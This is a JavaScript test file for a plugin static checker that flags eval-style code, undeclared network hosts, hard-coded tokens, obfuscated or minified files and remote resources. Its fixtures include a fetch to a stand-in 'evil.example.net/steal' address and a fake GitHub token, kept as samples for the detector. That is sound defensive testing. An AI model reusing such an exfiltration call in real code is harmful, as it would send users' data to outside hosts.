import assert from "node:assert/strict";
import { mkdirSync, mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { describe, it } from "node:test";
import { hostAllowed, readabilityProblems, staticChecks, urlHost } from "./lib/static.mjs";

function plugin(files) {
  const root = mkdtempSync(join(tmpdir(), "static-"));
  for (const [path, content] of Object.entries(files)) {
    mkdirSync(dirname(join(root, path)), { recursive: true });
    writeFileSync(join(root, path), content);
  }
  return root;
}

const summary = (problems) =>
  problems.map((problem) => `${problem.rule} ${problem.file}:${problem.line ?? ""}`);

describe("static checks", () => {
  it("passes readable code that talks to declared hosts", () => {
    const root = plugin({
      "src/a.ts": [
        'const r = await fetch("https://api.example.com/x");',
        `const s = fetch(\`https://api.example.com\${"$"}{path}\`);`,
        '// eval("in a comment")',
      ].join("\n"),
    });
    assert.deepEqual(staticChecks(root, { capabilities: { network: ["api.example.com"] } }), []);
  });

  it("finds code built from text, undeclared hosts and secrets", () => {
    const root = plugin({
      "src/a.ts": [
        "const f = new Function('return 1');",
        "eval(code);",
        'setTimeout("run()", 10);',
        "await import(name);",
        'fetch("https://evil.example.net/steal");',
        'new WebSocket("wss://socket.example.org");',
        'const token = "ghp_abcdefghijklmnopqrstuvwxyz0123456789";',
      ].join("\n"),
    });
    assert.deepEqual(
      summary(staticChecks(root, { capabilities: { network: ["*.example.com"] } })),
      [
        "secret src/a.ts:7",
        "no-eval src/a.ts:2",
        "no-eval src/a.ts:1",
        "no-eval src/a.ts:3",
        "no-eval src/a.ts:4",
        "network src/a.ts:5",
        "network src/a.ts:6",
      ],
    );
  });

  it("refuses minified, obfuscated and native files", () => {
    const root = plugin({
      "src/vendor.min.js": "x",
      "src/long.js": `const a = ${"1+".repeat(300)}1;`,
      "src/hex.js": "var _0x1a2b=1,_0x3c4d=2,_0x5e6f=3;",
      "src/lib.wasm": "\0asm",
      "src/notes.docx": "x",
    });
    const rules = summary(staticChecks(root, {}));
    assert.ok(rules.includes("readable-source src/vendor.min.js:"));
    assert.ok(rules.includes("readable-source src/long.js:1"));
    assert.ok(rules.includes("readable-source src/hex.js:"));
    assert.ok(rules.includes("unexpected-file src/lib.wasm:"));
    assert.ok(rules.includes("unexpected-file src/notes.docx:"));
  });

  it("checks canvas pages for remote resources", () => {
    const root = plugin({
      "assets/w/index.html":
        '<link rel="stylesheet" href="https://cdn.example.com/x.css"><script src="w.js"></script>',
      "assets/w/w.js": "window.spellbar.storage.get('x');",
      "assets/w/w.css": "body { background: url(//img.example.com/a.png); }",
    });
    const manifest = { widgets: [{ name: "w", kind: "canvas", entry: "assets/w/index.html" }] };
    assert.deepEqual(summary(staticChecks(root, manifest)), [
      "remote-resource assets/w/index.html:1",
      "remote-resource assets/w/w.css:1",
    ]);
  });

  it("warns about network access to any host", () => {
    const root = plugin({ "src/a.ts": "export {};" });
    const problems = staticChecks(root, { capabilities: { network: ["*"] } });
    assert.deepEqual(
      problems.map((problem) => problem.severity),
      ["warning"],
    );
  });

  it("asks for no sign-off a maintainer recorded, and for removing one no longer needed", () => {
    const root = plugin({ "src/a.ts": "export {};" });
    const reason = "Reads the feeds at the addresses the user enters.";
    assert.deepEqual(
      staticChecks(root, { capabilities: { network: ["*"] } }, { network: reason }),
      [],
    );
    assert.deepEqual(
      summary(
        staticChecks(
          root,
          { capabilities: { network: ["api.example.com"], shell: [{ cmd: "git" }] } },
          { network: reason },
        ),
      ),
      ["network spellbar-marketplace.json:", "shell spellbar.json:"],
    );
  });
});

describe("helpers", () => {
  it("reads hosts like the broker", () => {
    assert.equal(urlHost("https://user:pw@API.Example.com:8443/x?y"), "api.example.com");
    // biome-ignore lint/suspicious/noTemplateCurlyInString: a template literal as written in code
    assert.equal(urlHost("https://api.example.com${path}"), "api.example.com");
    assert.ok(hostAllowed("*.example.org", "a.example.org"));
    assert.ok(!hostAllowed("*.example.org", "example.org"));
    assert.ok(hostAllowed("*", "anything.test"));
  });

  it("long encoded strings decoded at run time count as hidden code", () => {
    const problems = readabilityProblems(`const s = atob("${"QUJD".repeat(60)}");`);
    assert.equal(problems.length, 1);
    assert.match(problems[0].message, /decodes a long encoded string/);
  });
});
